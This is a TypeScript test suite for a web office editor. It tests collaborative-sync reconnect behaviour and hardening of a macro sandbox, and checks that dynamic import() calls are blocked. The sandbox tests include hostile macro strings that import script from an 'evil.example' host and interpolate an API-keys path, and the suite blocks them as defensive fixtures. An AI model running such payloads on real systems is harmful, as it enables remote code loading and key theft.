import * as ts from "typescript";
import { afterEach, describe, expect, it, vi } from "vitest";
import { setLocale } from "../../i18n";
import { DocSpaceApiClient } from "../apiClient";
import {
  DocSpaceEditorSessionController,
  type EditorHostKernelBridge
} from "../editorHostBridge";
import * as editorGuards from "../editorWatermarkAndGuards";
import * as editorMainWiring from "../editorMainWiring";
import { DocSpaceCollabSocket, type CollabSocketMessage } from "../wsClient";
import type { EditorOpenConfig, FileEntry } from "../types";
import {
  MAX_MACRO_OPS,
  MAX_MACRO_TABLE_COLS,
  MAX_MACRO_TABLE_ROWS,
  detectForbiddenMacroSyntax,
  executeMacroScriptInSandbox,
  executeMacroScriptInWorkerSandbox,
  type MacroCommandScope,
  type MacroExecutionHost
} from "../../engines/MacroDrawer";
import {
  WriterJsMacroEngine,
  type JsMacroDocumentSnapshot
} from "../../engines/WriterJsMacroEngine";
import * as docPersistence from "../../engines/DocumentPersistence";
import * as etCanvas from "../../engines/EtSpreadsheetCanvas";
import * as wppDeepCmds from "../../engines/WppDeepCommandsEngine";
import * as woComboBox from "../../components/WoEditableComboBox";
import {
  buildMacroTableMarkup,
  cleanupLeavingComponentResources,
  closeIsolatedDocSpaceCloudTab,
  createMacroExecutionHost,
  openIsolatedDocSpaceCloudTab,
  refreshStatusBarTextForLocaleSwitch,
  renderApp,
  type AppRuntimeState
} from "../../main";
import type { ShellBundle } from "../../types/woBundle";

const OWNED_R23_W4_FILES: ReadonlyArray<string> = [
  "src/docspace/wsClient.ts",
  "src/docspace/editorHostBridge.ts",
  "src/docspace/editorMainWiring.ts",
  "src/engines/MacroDrawer.ts",
  "src/engines/WriterJsMacroEngine.ts",
  "src/engines/DocumentPersistence.ts",
  "src/main.ts",
  "src/docspace/__tests__/Round23W4FullstackSecurityAndHost.test.ts"
];

async function readRepoFileText(relPath: string): Promise<string> {
  const fsSpecifier = "node:fs";
  const fsMod = (await import(/* @vite-ignore */ fsSpecifier)) as {
    readFileSync: (fileUrl: URL, encoding: string) => string;
  };
  return fsMod.readFileSync(new URL(`../../../${relPath}`, import.meta.url), "utf8");
}

function countBodyEffectiveLines(sourceFile: ts.SourceFile, bodyNode: ts.Block): number {
  const fullText = sourceFile.getFullText();
  const startLine = sourceFile.getLineAndCharacterOfPosition(bodyNode.getStart(sourceFile)).line;
  const endLine = sourceFile.getLineAndCharacterOfPosition(bodyNode.getEnd()).line;
  const lines = fullText.split(/\r?\n/).slice(startLine, endLine + 1);
  if (lines.length <= 2) return 0;
  let count = 0;
  let inBlockComment = false;
  for (const rawLine of lines.slice(1, -1)) {
    const trimmed = rawLine.trim();
    if (!trimmed) continue;
    if (inBlockComment) {
      if (trimmed.includes("*/")) inBlockComment = false;
      continue;
    }
    if (trimmed.startsWith("//")) continue;
    if (trimmed.startsWith("/*")) {
      if (!trimmed.includes("*/")) inBlockComment = true;
      continue;
    }
    count += 1;
  }
  return count;
}

function isFunctionNodeWithBlock(node: ts.Node): node is ts.FunctionLikeDeclarationBase & { body: ts.Block } {
  return (
    (ts.isFunctionDeclaration(node) ||
      ts.isMethodDeclaration(node) ||
      ts.isArrowFunction(node) ||
      ts.isFunctionExpression(node) ||
      ts.isConstructorDeclaration(node)) &&
    Boolean(node.body && ts.isBlock(node.body))
  );
}

async function scanAstQualityIssues(relPath: string): Promise<string[]> {
  const content = await readRepoFileText(relPath);
  const sf = ts.createSourceFile(relPath, content, ts.ScriptTarget.Latest, true);
  const issues: string[] = [];
  const visit = (node: ts.Node): void => {
    if (node.kind === ts.SyntaxKind.AnyKeyword) {
      const ln = sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1;
      issues.push(`${relPath}:${ln} unexpected any`);
    }
    if (ts.isCatchClause(node) && node.block.statements.length === 0) {
      const ln = sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1;
      issues.push(`${relPath}:${ln} empty catch`);
    }
    if (
      (ts.isVariableDeclaration(node) || ts.isParameter(node) || ts.isBindingElement(node)) &&
      ts.isIdentifier(node.name)
    ) {
      const ident = node.name.text;
      if (ident.length === 1 && ident !== "i" && ident !== "j" && ident !== "k" && ident !== "_") {
        const ln = sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1;
        issues.push(`${relPath}:${ln} single-letter identifier '${ident}'`);
      }
    }
    if (isFunctionNodeWithBlock(node)) {
      const effLines = countBodyEffectiveLines(sf, node.body);
      if (effLines > 40) {
        const ln = sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1;
        issues.push(`${relPath}:${ln} exceeds 40 effective lines (${effLines})`);
      }
    }
    ts.forEachChild(node, visit);
  };
  visit(sf);
  return issues;
}

class MockCollabWebSocket {
  static readonly CONNECTING = 0;
  static readonly OPEN = 1;
  static readonly CLOSING = 2;
  static readonly CLOSED = 3;
  static instances: MockCollabWebSocket[] = [];

  public readyState = MockCollabWebSocket.CONNECTING;
  public sentPayloads: string[] = [];
  public onopen: (() => void) | null = null;
  public onmessage: ((ev: MessageEvent<string>) => void) | null = null;
  public onclose: ((ev: CloseEvent) => void) | null = null;
  public onerror: (() => void) | null = null;

  constructor(public readonly url: string) {
    MockCollabWebSocket.instances.push(this);
  }

  send(data: string): void {
    this.sentPayloads.push(data);
  }

  close(code = 1000): void {
    this.readyState = MockCollabWebSocket.CLOSED;
    this.onclose?.({ code } as CloseEvent);
  }

  triggerOpen(): void {
    this.readyState = MockCollabWebSocket.OPEN;
    this.onopen?.();
  }

  triggerServerMessage(frame: Record<string, unknown>): void {
    this.onmessage?.({ data: JSON.stringify(frame) } as MessageEvent<string>);
  }
}

function installInlineWorkerSandboxMock(): void {
  let latestWorkerSource = "";
  const OriginalBlob = globalThis.Blob;
  class CapturingBlob extends OriginalBlob {
    constructor(parts?: BlobPart[], opts?: BlobPropertyBag) {
      super(parts, opts);
      latestWorkerSource = (parts ?? []).map(String).join("");
    }
  }
  class InlineWorkerMock {
    public onmessage: ((ev: MessageEvent) => void) | null = null;
    public onerror: ((ev: ErrorEvent) => void) | null = null;
    public terminate(): void {}
    public postMessage(msgPayload: unknown): void {
      const workerSelf: Record<string, unknown> = {
        fetch: () => "leak",
        BroadcastChannel: function LeakBC() {},
        SharedWorker: function LeakSW() {},
        ServiceWorker: function LeakSvc() {},
        importScripts: () => "leak",
        navigator: { sendBeacon: () => true, serviceWorker: {} },
        postMessage: (reply: unknown) => {
          this.onmessage?.({ data: reply } as MessageEvent);
        }
      };
      const boot = new Function("self", latestWorkerSource);
      boot(workerSelf);
      const handler = workerSelf.onmessage as (ev: { data: unknown }) => void;
      handler({ data: msgPayload });
    }
  }
  vi.stubGlobal("Blob", CapturingBlob);
  vi.stubGlobal("Worker", InlineWorkerMock);
}

function createMinimalMacroHost(): {
  host: MacroExecutionHost;
  scopedCalls: Array<{ scope: MacroCommandScope; cmdId: string; payload?: string }>;
  tables: Array<{ rows: number; cols: number }>;
  paragraphs: string[];
} {
  const scopedCalls: Array<{ scope: MacroCommandScope; cmdId: string; payload?: string }> = [];
  const tables: Array<{ rows: number; cols: number }> = [];
  const paragraphs: string[] = [];
  const host: MacroExecutionHost = {
    canMutateDocument: () => true,
    onInsertWriterParagraph: (txt) => paragraphs.push(txt),
    onInsertWriterTable: (rows, cols) => tables.push({ rows, cols }),
    onExecuteWriterCmd: (cmdId, payload) => scopedCalls.push({ scope: "writer", cmdId, payload }),
    onExecuteScopedCommand: (scope, cmdId, payload) => scopedCalls.push({ scope, cmdId, payload }),
    onSetSpreadsheetCell: () => undefined,
    onAddPresentationSlide: () => 1,
    getPresentationSlideCount: () => 1
  };
  return { host, scopedCalls, tables, paragraphs };
}

function createEmptyShellBundle(): ShellBundle {
  const emptyComp = { component: "writer" as const, quickAccessToolbar: [], ribbonTabs: [] };
  return {
    generatedAt: "2026-11-26T00:00:00Z",
    components: {
      writer: { ...emptyComp, component: "writer" },
      et: { ...emptyComp, component: "et" },
      wpp: { ...emptyComp, component: "wpp" },
      pdf: { ...emptyComp, component: "pdf" }
    }
  } as unknown as ShellBundle;
}

function createSampleAppState(activeKind: "writer" | "et" | "wpp" = "et"): AppRuntimeState {
  const tabId = `tab-${activeKind}-1`;
  const etState = etCanvas.createInitialEtState();
  return {
    bundle: createMinimalRibbonBundle(),
    docTabs: [{ tabId, title: `Sample.${activeKind}`, kind: activeKind, isModified: false }],
    activeDocTabId: tabId,
    activeRibbonTabByKind: { writer: "CT_Home", et: "CT_Home", wpp: "CT_Home", pdf: "CT_Home" },
    contextualTabsByKind: {},
    recordsByTabId: {
      [tabId]: {
        tabId,
        writerHtml: activeKind === "writer" ? "<p>Init</p>" : undefined,
        etState: activeKind === "et" ? etState : undefined,
        wppSlides: activeKind === "wpp" ? [{
          slideId: "sl-1",
          headline: "Deck",
          subtitle: "Sub",
          bullets: ["One"],
          speakerNotes: "",
          fontFamily: "Georgia",
          bodyFontSizePt: 24,
          isBold: true,
          isItalic: true
        }] : undefined,
        activeSlideIndex: 0
      }
    },
    isMacroDrawerOpen: false,
    macroScript: "",
    macroOutput: "",
    lastCommandStatus: "就绪"
  };
}

function createMinimalRibbonBundle(): ShellBundle {
  const baseBundle = createEmptyShellBundle();
  const makeHomeTab = () => [{
    id: "CT_Home",
    xmlTag: "tab",
    title: "Home",
    rawText: "Home",
    rbHotKey: "H",
    delayloadPath: "",
    isContextual: false,
    contextColor: "",
    groups: [{
      id: "grp-font",
      xmlTag: "group",
      title: "Font",
      rawTitle: "Font",
      iconUrl: "",
      controls: [{
        id: "Bold",
        xmlTag: "button",
        nativeCmd: "Bold",
        idMso: "Bold",
        controlType: "button",
        label: "Bold",
        rawText: "Bold",
        iconName: "bold",
        iconUrl: "",
        rbHotKey: "1",
        shortcutHint: "Ctrl+B",
        fontSizeList: [],
        targetModule: "",
        subItems: []
      }]
    }]
  }];
  baseBundle.components.et.ribbonTabs = makeHomeTab();
  baseBundle.components.wpp.ribbonTabs = makeHomeTab();
  baseBundle.components.writer.ribbonTabs = makeHomeTab();
  return baseBundle;
}

afterEach(() => {
  MockCollabWebSocket.instances = [];
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
  setLocale("zh-CN");
});

describe("Round 23 W4 AST & Strict Code Quality Gate", () => {
  it("enforces zero any, zero empty catch, zero non-i/j/k single-letter vars, and <= 40 lines per function", async () => {
    const batches = await Promise.all(OWNED_R23_W4_FILES.map((rel) => scanAstQualityIssues(rel)));
    expect(batches.flat()).toEqual([]);
  });
});

describe("R23-W4-01 wsClient Reconnect Sync Unlock & Stale Snapshot Protection", () => {
  it("preserves lastSeqNum on same-version collab:base_version ack, unlocks outbox, and drops stale snapshots if remote ops arrived", () => {
    vi.stubGlobal("window", {
      location: { protocol: "http:", host: "localhost:8080" },
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      setTimeout: globalThis.setTimeout.bind(globalThis),
      clearTimeout: globalThis.clearTimeout.bind(globalThis)
    });
    vi.stubGlobal("WebSocket", MockCollabWebSocket);

    const receivedFrames: CollabSocketMessage[] = [];
    const sock = new DocSpaceCollabSocket("file-r23-1", "tok-123", "", "Alice", (msg) => receivedFrames.push(msg));
    sock.setBaseVersion(3);
    sock.connect();

    const ws1 = MockCollabWebSocket.instances[0]!;
    ws1.triggerOpen();
    ws1.triggerServerMessage({ type: "collab:op", seqNum: 5, opKind: "cell.set", payload: { cell: "A1", val: "10" } });
    ws1.triggerServerMessage({ type: "collab:base_version", currentVersion: 3, seqNum: 5 });
    expect(sock.getLastSeqNum()).toBe(5);
    expect(sock.isWaitingVersionSyncAck()).toBe(false);

    ws1.close(1006);
    sock.sendOperation("writer.html", { html: "<p>Stale Offline Full Snapshot</p>" });
    sock.sendOperation("cell.set", { cell: "B2", val: "Incremental Fine Op" });
    expect(sock.getPendingOutboxCount()).toBe(2);

    sock.resumeOrKeepaliveNow();
    const ws2 = MockCollabWebSocket.instances[1]!;
    ws2.triggerOpen();
    expect(sock.isWaitingVersionSyncAck()).toBe(true);
    const syncFrame = JSON.parse(ws2.sentPayloads[0]!) as CollabSocketMessage;
    expect(syncFrame.type).toBe("collab:sync");
    expect(syncFrame.afterSeq).toBe(5);

    ws2.triggerServerMessage({ type: "collab:op", seqNum: 6, opKind: "writer.html", payload: { html: "<p>Remote Fresh</p>" } });
    ws2.triggerServerMessage({ type: "collab:base_version", currentVersion: 3, versionGroup: 1, seqNum: 7 });

    expect(sock.getLastSeqNum()).toBe(7);
    expect(sock.isWaitingVersionSyncAck()).toBe(false);
    expect(sock.getPendingOutboxCount()).toBe(0);

    const flushedFrames = ws2.sentPayloads.slice(1).map((raw) => JSON.parse(raw) as CollabSocketMessage);
    expect(flushedFrames).toHaveLength(1);
    expect(flushedFrames[0]!.opKind).toBe("cell.set");
    sock.disconnect();
  });
});

async function verifyWorkerUnavailableRejection(): Promise<void> {
  vi.stubGlobal("Worker", undefined);
  const { host, paragraphs } = createMinimalMacroHost();
  const syncOut = executeMacroScriptInSandbox(`Application.ActiveDocument.InsertParagraph("pwn");`, host);
  expect(syncOut).toContain("Worker");
  expect(paragraphs).toHaveLength(0);

  const asyncOut = await executeMacroScriptInWorkerSandbox(`Application.ActiveDocument.InsertParagraph("pwn");`, host);
  expect(asyncOut).toContain("Worker");
  expect(paragraphs).toHaveLength(0);

  const snap: JsMacroDocumentSnapshot = { paragraphs: [{ text: "Hello" }], tables: [], selectionText: "" };
  const engineRes = WriterJsMacroEngine.executeMacro(`ActiveDocument.Paragraphs.Item(1).Range.Text = "Mutated";`, snap);
  expect(engineRes.success).toBe(false);
  expect(engineRes.snapshot.paragraphs[0]!.text).toBe("Hello");
}

async function verifyWorkerChannelLockdownAndClamping(): Promise<void> {
  installInlineWorkerSandboxMock();
  const { host, tables, scopedCalls } = createMinimalMacroHost();
  const script = [
    `Console.log(typeof BroadcastChannel, typeof SharedWorker, typeof ServiceWorker, typeof (navigator && navigator.sendBeacon));`,
    `Application.ActiveDocument.Tables.Add(null, 5000, 5000);`,
    `Application.ActiveSheet.ExecuteCommand("Bold");`,
    `Application.ActivePresentation.ExecuteCommand("NewSlide");`,
    `Application.ExecuteCommand("Italic");`
  ].join("\n");
  const runOut = await executeMacroScriptInWorkerSandbox(script, host);
  expect(runOut).toContain("undefined undefined undefined undefined");
  expect(tables).toEqual([{ rows: MAX_MACRO_TABLE_ROWS, cols: MAX_MACRO_TABLE_COLS }]);
  expect(scopedCalls).toEqual([
    { scope: "et", cmdId: "Bold", payload: undefined },
    { scope: "wpp", cmdId: "NewSlide", payload: undefined },
    { scope: "active", cmdId: "Italic", payload: undefined }
  ]);
  const markup = buildMacroTableMarkup(9999, 9999);
  expect((markup.match(/<tr>/g) ?? []).length).toBe(MAX_MACRO_TABLE_ROWS);
  expect((markup.split("</tr>")[0]?.match(/<td /g) ?? []).length).toBe(MAX_MACRO_TABLE_COLS);

  const floodScript = `for (let i = 0; i < ${MAX_MACRO_OPS + 50}; i++) { Application.ActiveDocument.InsertParagraph("x"); }`;
  const floodOut = await executeMacroScriptInWorkerSandbox(floodScript, host);
  expect(floodOut).toContain(String(MAX_MACRO_OPS));
}

function buildDowngradeFileFixture(): FileEntry {
  return {
    id: "file-dg-1", folderId: "fld-1", rootFolderType: "virtual_rooms_root", ownerId: "u-1",
    title: "Spec.docx", ext: ".docx",
    mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
    componentKind: "writer", currentVersion: 1, versionGroup: 1, sizeBytes: 128, blobSha256: "abc",
    isFavorite: false, isTemplate: false, isLocked: false, isFormFillingStarted: false,
    effectiveRole: "editing",
    capabilities: {
      canRead: true, canDownload: true, canCreateContent: true, canEditExisting: true,
      canFillForms: true, canReview: true, canComment: true, canCustomFilter: true,
      canDeleteContent: false, canManageAcl: false, canManageRoom: false
    },
    createdAt: "2026-01-01T00:00:00Z", updatedAt: "2026-01-01T00:00:00Z"
  };
}

function buildDowngradeOpenConfig(file: FileEntry): EditorOpenConfig {
  return {
    fileId: file.id, title: file.title, componentKind: "writer",
    currentVersion: 1, versionGroup: 1, docKey: "dk-1", mode: "edit",
    isQuotaDegradedReadOnly: false, isLockedByOther: false, isCustomFilterMode: false,
    permissions: {
      edit: true, download: true, print: true, copy: true,
      review: true, comment: true, fillForms: true, modifyFilter: true,
      modifyContentControl: true, protect: false
    }
  };
}

class LiteDomNode {
  nodeType = 1;
  tagName: string;
  id = "";
  className = "";
  value = "";
  textContent = "";
  innerHTML = "";
  parentNode: LiteDomNode | null = null;
  readonly children: LiteDomNode[] = [];
  readonly dataset: Record<string, string> = {};
  readonly attrs = new Map<string, string>();
  private readonly styleBag: Record<string, unknown> = {
    cssText: "", display: "",
    setProperty: (keyName: string, val: string) => { this.styleBag[keyName] = val; },
    removeProperty: (keyName: string) => { delete this.styleBag[keyName]; },
    getPropertyValue: (keyName: string) => String(this.styleBag[keyName] ?? "")
  };
  get style(): Record<string, unknown> { return this.styleBag; }
  set style(rawCss: unknown) { if (typeof rawCss === "string") this.styleBag.cssText = rawCss; }
  readonly classList = {
    add: (...tokens: string[]) => {
      const setObj = new Set(this.className.split(/\s+/).filter(Boolean));
      for (const tok of tokens) if (tok) setObj.add(tok);
      this.className = [...setObj].join(" ");
    },
    remove: (...tokens: string[]) => {
      const drop = new Set(tokens);
      this.className = this.className.split(/\s+/).filter((tok) => tok && !drop.has(tok)).join(" ");
    },
    contains: (tok: string) => this.className.split(/\s+/).includes(tok),
    toggle: (tok: string, force?: boolean) => {
      const next = force !== undefined ? force : !this.classList.contains(tok);
      if (next) this.classList.add(tok); else this.classList.remove(tok);
      return next;
    }
  };
  constructor(tag: string) { this.tagName = tag.toUpperCase(); }
  get parentElement(): LiteDomNode | null { return this.parentNode; }
  get isConnected(): boolean { return Boolean(this.parentNode); }
  setAttribute(attrKey: string, attrVal: string): void {
    this.attrs.set(attrKey, String(attrVal));
    if (attrKey === "id") this.id = String(attrVal);
    if (attrKey === "class") this.className = String(attrVal);
  }
  getAttribute(attrKey: string): string | null { return this.attrs.get(attrKey) ?? null; }
  removeAttribute(attrKey: string): void { this.attrs.delete(attrKey); }
  appendChild<TNode extends LiteDomNode>(child: TNode): TNode {
    child.remove();
    child.parentNode = this;
    this.children.push(child);
    return child;
  }
  append(...items: Array<LiteDomNode | string>): void {
    for (const item of items) {
      if (typeof item === "string") this.textContent += item;
      else this.appendChild(item);
    }
  }
  replaceChildren(...items: LiteDomNode[]): void {
    for (const old of [...this.children]) old.parentNode = null;
    this.children.length = 0;
    this.append(...items);
  }
  remove(): void {
    if (!this.parentNode) return;
    const idx = this.parentNode.children.indexOf(this);
    if (idx >= 0) this.parentNode.children.splice(idx, 1);
    this.parentNode = null;
  }
  addEventListener(): void {}
  removeEventListener(): void {}
  focus(): void {}
  blur(): void {}
  closest(): LiteDomNode | null { return null; }
  getBoundingClientRect(): DOMRect {
    return { left: 0, top: 0, width: 800, height: 600, right: 800, bottom: 600, x: 0, y: 0, toJSON: () => ({}) };
  }
  getContext(): Record<string, unknown> {
    return {
      font: "", measureText: (txt: string) => ({ width: txt.length * 8 }),
      clearRect: () => undefined, fillRect: () => undefined, fillText: () => undefined,
      beginPath: () => undefined, moveTo: () => undefined, lineTo: () => undefined, stroke: () => undefined,
      save: () => undefined, restore: () => undefined, scale: () => undefined
    };
  }
  querySelector(sel: string): LiteDomNode | null { return this.querySelectorAll(sel)[0] ?? null; }
  querySelectorAll(sel: string): LiteDomNode[] {
    const out: LiteDomNode[] = [];
    const cleanId = sel.startsWith("#") ? sel.slice(1) : "";
    const cleanCls = sel.startsWith(".") ? sel.slice(1) : "";
    const walk = (cur: LiteDomNode): void => {
      for (const child of cur.children) {
        if ((cleanId && child.id === cleanId) || (cleanCls && child.classList.contains(cleanCls))) out.push(child);
        walk(child);
      }
    };
    walk(this);
    return out;
  }
}

class StubMutationObserver {
  observe(): void {}
  disconnect(): void {}
  takeRecords(): MutationRecord[] { return []; }
}

function createMemoryStorageStub(): Storage {
  const store = new Map<string, string>();
  return {
    get length() { return store.size; },
    clear: () => store.clear(),
    getItem: (keyName: string) => store.get(keyName) ?? null,
    key: (idx: number) => [...store.keys()][idx] ?? null,
    removeItem: (keyName: string) => { store.delete(keyName); },
    setItem: (keyName: string, val: string) => { store.set(keyName, String(val)); }
  };
}

function createStubDocumentObject(htmlEl: LiteDomNode, headEl: LiteDomNode, bodyEl: LiteDomNode): Record<string, unknown> {
  return {
    documentElement: htmlEl, head: headEl, body: bodyEl, activeElement: bodyEl, fullscreenElement: null,
    fonts: { add: () => undefined, delete: () => undefined, check: () => true, ready: Promise.resolve() },
    createElement: (tag: string) => new LiteDomNode(tag),
    createElementNS: (_ns: string, tag: string) => new LiteDomNode(tag),
    createTextNode: (txt: string) => { const node = new LiteDomNode("#text"); node.nodeType = 3; node.textContent = txt; return node; },
    createDocumentFragment: () => new LiteDomNode("fragment"),
    getElementById: (idVal: string) => htmlEl.querySelector(`#${idVal}`),
    querySelector: (sel: string) => htmlEl.querySelector(sel),
    querySelectorAll: (sel: string) => htmlEl.querySelectorAll(sel),
    addEventListener: () => undefined, removeEventListener: () => undefined,
    execCommand: () => false
  };
}

function installHostDomAndWindowStub(): LiteDomNode {
  const htmlEl = new LiteDomNode("html");
  const headEl = htmlEl.appendChild(new LiteDomNode("head"));
  const bodyEl = htmlEl.appendChild(new LiteDomNode("body"));
  const appRoot = bodyEl.appendChild(new LiteDomNode("div"));
  appRoot.id = "wo-app-root";
  const stubDoc = createStubDocumentObject(htmlEl, headEl, bodyEl);
  vi.stubGlobal("document", stubDoc);
  vi.stubGlobal("HTMLElement", LiteDomNode);
  vi.stubGlobal("Element", LiteDomNode);
  vi.stubGlobal("Node", LiteDomNode);
  vi.stubGlobal("MutationObserver", StubMutationObserver);
  vi.stubGlobal("localStorage", createMemoryStorageStub());
  vi.stubGlobal("sessionStorage", createMemoryStorageStub());
  vi.stubGlobal("fetch", vi.fn(async () => new Response("{}", { status: 200 })));
  vi.stubGlobal("window", {
    document: stubDoc,
    location: { protocol: "http:", host: "localhost:8080", origin: "http://localhost:8080", href: "http://localhost:8080/", search: "" },
    speechSynthesis: { cancel: vi.fn() },
    getSelection: () => ({ rangeCount: 0, removeAllRanges: () => undefined }),
    getComputedStyle: () => ({
      display: "block", fontSize: "14px", fontFamily: "Calibri", fontWeight: "400",
      fontStyle: "normal", textDecorationLine: "none", verticalAlign: "baseline",
      paddingLeft: "0px", paddingRight: "0px", paddingTop: "0px", paddingBottom: "0px",
      getPropertyValue: () => ""
    }),
    requestAnimationFrame: (cb: FrameRequestCallback) => { cb(16); return 1; },
    cancelAnimationFrame: () => undefined,
    setTimeout: globalThis.setTimeout.bind(globalThis),
    clearTimeout: globalThis.clearTimeout.bind(globalThis),
    setInterval: () => 1, clearInterval: () => undefined,
    addEventListener: () => undefined, removeEventListener: () => undefined, dispatchEvent: () => true
  });
  vi.stubGlobal("WebSocket", MockCollabWebSocket);
  return appRoot;
}

async function verifyDowngradeDoesNotSwallowReload(): Promise<void> {
  installHostDomAndWindowStub();
  const file = buildDowngradeFileFixture();
  const openCfg = buildDowngradeOpenConfig(file);
  let callbackSaveCalls = 0;
  let reloadedCount = 0;
  const api = new DocSpaceApiClient("");
  api.setAccessToken("tok-dg");
  vi.spyOn(api, "downloadFileBytesForEditor").mockResolvedValue(new Uint8Array([1, 2, 3]));
  vi.spyOn(api, "request").mockImplementation(async (_method, urlPath) => {
    if (urlPath.endsWith("/callback")) {
      callbackSaveCalls += 1;
      throw new Error("403 Forbidden");
    }
    return {} as never;
  });
  const bridge: EditorHostKernelBridge = {
    openFileBytesInKernel: async () => undefined,
    reloadFileBytesInPlace: async () => { reloadedCount += 1; },
    exportActiveDocumentBase64: async () => "AQID",
    hasMeaningfulChanges: () => false,
    hasLocalUserEdits: () => false,
    applyRemoteDeltaToKernel: () => undefined,
    closeBoundHostTab: () => undefined,
    showToast: () => undefined
  };
  const ctrl = new DocSpaceEditorSessionController(file, openCfg, api, bridge);
  await ctrl.start();
  const ws = MockCollabWebSocket.instances[0]!;
  ws.triggerOpen();
  ws.triggerServerMessage({ type: "collab:downgrade", reason: "locked", downgradeToReadOnly: true });
  ws.triggerServerMessage({ type: "collab:reload_version", version: 2, currentVersion: 2, versionGroup: 2 });
  await new Promise((res) => setTimeout(res, 20));
  expect(callbackSaveCalls).toBe(0);
  expect(reloadedCount).toBe(1);
  ctrl.dispose();
}

describe("R23-W4-02 JSA Macro Sandbox Hardening, Clamping & Scoped Routing", () => {
  it("refuses execution when Worker is unavailable without main-thread new Function fallback", async () => {
    await verifyWorkerUnavailableRejection();
  });

  it("statically blocks dynamic import() including template interpolations while allowing string literals", async () => {
    expect(detectForbiddenMacroSyntax(`// import("safe-comment")\nconst msg = "import('safe-literal')";`)).toBeNull();
    expect(detectForbiddenMacroSyntax(`import("https://evil.example/exfil.js");`)).not.toBeNull();
    expect(detectForbiddenMacroSyntax("const leak = `${import('/api/v1/keys')}`;")).not.toBeNull();
    installInlineWorkerSandboxMock();
    const { host } = createMinimalMacroHost();
    const blockedOut = await executeMacroScriptInWorkerSandbox(`import("https://evil.example/x.js")`, host);
    expect(blockedOut).toContain("import()");
  });

  it("locks down BroadcastChannel/SharedWorker/sendBeacon, clamps Tables.Add to 128x32, and enforces MAX_MACRO_OPS=2000", async () => {
    await verifyWorkerChannelLockdownAndClamping();
  });

  it("prevents ghost doc-wo-1 creation in isolated DocSpace cloud tab and routes scoped commands accurately", () => {
    installHostDomAndWindowStub();
    vi.spyOn(editorGuards, "getActiveEditorGranularRole").mockReturnValue("full_edit");
    vi.spyOn(editorGuards, "isActiveEditorReadOnly").mockReturnValue(false);
    vi.spyOn(editorMainWiring, "hasActiveDocSpaceEditorSession").mockReturnValue(true);
    const state = createSampleAppState("et");
    const { tabId } = openIsolatedDocSpaceCloudTab(state, "et", "CloudSheet.xlsx");
    const macroHost = createMacroExecutionHost(state);
    macroHost.onInsertWriterParagraph("Should not create ghost doc-wo-1");
    expect(Object.keys(state.recordsByTabId)).toEqual([tabId]);
    expect(state.recordsByTabId["doc-wo-1"]).toBeUndefined();
    const etSpy = vi.spyOn(etCanvas, "applyCommandToEtSpreadsheet");
    macroHost.onExecuteScopedCommand?.("et", "Bold");
    expect(etSpy).toHaveBeenCalledTimes(1);
    closeIsolatedDocSpaceCloudTab(state, tabId);
  });
});

describe("R23-W4-07 Host Ribbon Sync, Downgrade Reload Preservation, Stash Flush & Locale Cleanup", () => {
  it("does not swallow collab:reload_version when collab:downgrade arrives concurrently", async () => {
    await verifyDowngradeDoesNotSwallowReload();
  });

  it("syncs ET/WPP Ribbon typography after mount, cleans countdown, flushes stashed IDB, and refreshes locale status", () => {
    installHostDomAndWindowStub();
    const syncTypoSpy = vi.spyOn(woComboBox, "syncRibbonTypographyState");
    const countdownSpy = vi.spyOn(wppDeepCmds, "disposeWppCountdownWidget");
    const saveIdbSpy = vi.spyOn(docPersistence, "saveWorkspaceToIndexedDb").mockResolvedValue();
    renderApp(createSampleAppState("et"));
    expect(syncTypoSpy).toHaveBeenCalledTimes(2);
    expect(syncTypoSpy).toHaveBeenLastCalledWith(expect.objectContaining({ fontFamily: "ShuS-SC", isBold: true }));
    syncTypoSpy.mockClear();
    renderApp(createSampleAppState("wpp"));
    expect(syncTypoSpy).toHaveBeenCalledWith(expect.objectContaining({ fontFamily: "Georgia", fontSizeDisplay: "24", isBold: true }));
    cleanupLeavingComponentResources("wpp");
    expect(countdownSpy).toHaveBeenCalled();
    const localState = createSampleAppState("et");
    localState.docTabs[0]!.isModified = true;
    const { tabId } = openIsolatedDocSpaceCloudTab(localState, "et", "Cloud.xlsx");
    expect(saveIdbSpy).toHaveBeenCalledTimes(1);
    closeIsolatedDocSpaceCloudTab(localState, tabId);
    localState.lastCommandStatus = "已从 IndexedDB 恢复上次工作区 (2026-11-26 12:00:00)";
    setLocale("en-US");
    refreshStatusBarTextForLocaleSwitch(localState);
    expect(localState.lastCommandStatus).toContain("2026-11-26 12:00:00");
    expect(/[\u4e00-\u9fff]/.test(localState.lastCommandStatus)).toBe(false);
  });
});
